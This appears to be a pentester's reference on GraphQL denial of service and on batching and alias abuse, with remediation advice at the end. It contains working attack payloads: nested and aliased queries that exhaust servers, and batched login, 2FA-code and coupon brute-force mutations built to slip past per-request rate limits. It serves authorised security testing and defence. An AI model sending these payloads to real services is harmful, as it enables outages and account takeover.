# DoS, Batching & Alias Abuse

Two related failures: a query language that lets one request do unbounded work (**DoS**),
and a transport that counts HTTP requests while executing thousands of operations
(**batching/alias** → rate-limit, OTP/2FA, login brute). Legend: `‹…›` placeholder · `▸`
technique · `⚑` gotcha · `★` high-signal.

> ⚑ **Keep it bounded on live targets.** Prove the *absence of limits* with a small,
> measurable PoC (e.g. depth 10, 200 aliases) and stop — do not sustain an outage. For
> brute force, use your own test accounts only. A single controlled request that completes
> far slower than baseline, or returns an unexpected auth success, is enough to report.

---

## Part 1 — Denial of service

GraphQL DoS exists when the server has **no depth limit, no complexity/cost analysis, no
alias/field cap, and no size cap**. Measure response time vs a baseline query.

**▸ Deeply nested query ★.** A cyclic relationship (`author↔posts`, `user↔friends`) lets a
short query force deep/exponential resolution:
```graphql
{ post { author { posts { author { posts { author { posts { id } } } } } } } }
```

**▸ Circular/recursive relationship.** Any A→B→A edge pair fans out; each level multiplies
resolver calls and DB round-trips (the classic N+1 amplifier).

**▸ Circular fragment.** Self/mutually referential fragments:
```graphql
fragment A on Query { ...B }   fragment B on Query { ...A }   query { ...A }
```
⚑ Spec-compliant engines reject fragment cycles at validation — but mis-handling causes
parser blowups, and **nested named fragments** drove **CVE-2025-32032** (Apollo Router
query-planner thread-pool exhaustion). Test, don't assume.

**▸ Field duplication ★.** Repeat the same field many times — each resolves separately
(identical sibling fields are only merged when truly identical; vary nothing and many
engines still re-resolve, or use aliases below):
```graphql
{ me { email email email email email email email email } }
```

**▸ Alias-based field overloading ★.** The reliable multiplier — aliases give each copy a
unique name so none are merged. 1000 aliases = 1000 resolver executions in one request:
```graphql
{ a1:expensiveSearch(q:"x"){id} a2:expensiveSearch(q:"x"){id} … a1000:expensiveSearch(q:"x"){id} }
```

**▸ Directive overloading.** Pile repeated directives to stress validation/parsing:
```graphql
{ me { email @include(if:true) @include(if:true) @include(if:true) … } }
```

**▸ Unbounded list / `first:` argument ★.** No page cap → request everything, nested:
```graphql
{ posts(first: 99999999){ comments(first: 99999999){ author{ name } } } }
```

**▸ Array-batch amplification.** One HTTP body, many heavy operations — multiplies all of
the above and usually evades per-request limits:
```json
[{"query":"{posts(first:100000){id}}"},{"query":"{posts(first:100000){id}}"}, …]
```

**▸ Introspection-as-DoS.** The recursive `IntrospectionQuery` on a large schema is itself
heavy; deep `ofType` chains amplify. Pairs with circular-fragment bugs on weak planners.

**Confirming depth/cost limits are absent:**
```
baseline:   { me { id } }                        → t0 ms
probe:      depth-10 nested / 200-alias query     → t1 ms
no limit ⇒ t1 ≫ t0 and no "query too deep / too complex / exceeds maximum" error.
```
See [Escape — GraphQL batching/aliasing DoS](https://escape.tech/blog/graphql-batch-attacks-cause-dos/).

---

## Part 2 — Batching & aliases for rate-limit / auth bypass

The pivotal fact: **rate limits, WAFs, IDS/IPS, and OTP/2FA counters usually sit at the
HTTP routing layer and count requests — not GraphQL operations.** One request can carry
thousands of operations, so those controls never increment.

### Two batching mechanisms

**▸ Array batching ★.** POST a JSON array; the server executes each element:
```json
[{"query":"mutation{login(user:\"carlos\",password:\"p1\"){token}}"},
 {"query":"mutation{login(user:\"carlos\",password:\"p2\"){token}}"}]
```
⚑ Disabled by default in Apollo Server v4; still common in Yoga/graphql-ruby/graphene and
anything behind a batching HTTP link.

**▸ Alias batching ★.** Pack many calls into one operation via aliases — works even when
array batching is off (the field is repeated under distinct names):
```graphql
mutation { t1:login(user:"carlos",password:"p1"){token}
           t2:login(user:"carlos",password:"p2"){token}
           t3:login(user:"carlos",password:"p3"){token} }
```

### High-value targets

**▸ OTP / 2FA brute ★.** Sweep a 4–6 digit space in a handful of requests; the per-request
limiter never fires (a 4-digit code = 10 000 aliases, splittable across a few requests):
```graphql
mutation {
  c0000:verify2FA(otp:"0000"){ token }
  c0001:verify2FA(otp:"0001"){ token }
  …
  c9999:verify2FA(otp:"9999"){ token }
}
```
Real-world: admin logins gated by a 4-digit OTP brute-forced to an admin JWT via batching.

**▸ Password / login brute ★.** The PortSwigger rate-limit-bypass lab pattern:
```graphql
query { a:login(u:"carlos",p:"123456"){success}
        b:login(u:"carlos",p:"password"){success}
        c:login(u:"carlos",p:"qwerty"){success} … }
```

**▸ Coupon / discount / gift-card validity.** Enumerate a code space in one request:
```graphql
query { d1:isValidDiscount(code:1){valid} d2:isValidDiscount(code:2){valid} … }
```

**▸ User / email enumeration oracle.** Batch existence checks (signup/reset/login) to
enumerate accounts without tripping anti-automation.

**▸ Variable-set batching.** One parameterized op + an array of variable sets — identical
body text, many values → also dodges body-pattern WAF signatures:
```json
[{"query":"query($c:Int){isValidDiscount(code:$c){valid}}","variables":{"c":1}},
 {"query":"query($c:Int){isValidDiscount(code:$c){valid}}","variables":{"c":2}}]
```

### Why defenses miss it (call this out in the report)

- Nginx `limit_req`, API-gateway quotas, and WAF rate rules count **HTTP requests**.
- WAF/IDS/SIEM see **one** request body; the inner operations are invisible to signatures.
- OTP/2FA/login attempt counters increment per request, not per operation.

### What a fix looks like (remediation)

Cap aliases and top-level fields per operation; disable array batching for sensitive
operations; rate-limit *inside* the GraphQL execution layer (per operation/field/object),
not just at the HTTP edge; add query depth + cost/complexity analysis and a max query
size. See [OWASP GraphQL Cheat Sheet — batching](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html),
[Checkmarx — GraphQL batching attack](https://checkmarx.com/blog/didnt-notice-your-rate-limiting-graphql-batching-attack/),
[PentesterLab — batching attack](https://pentesterlab.com/glossary/graphql-batching-attack).
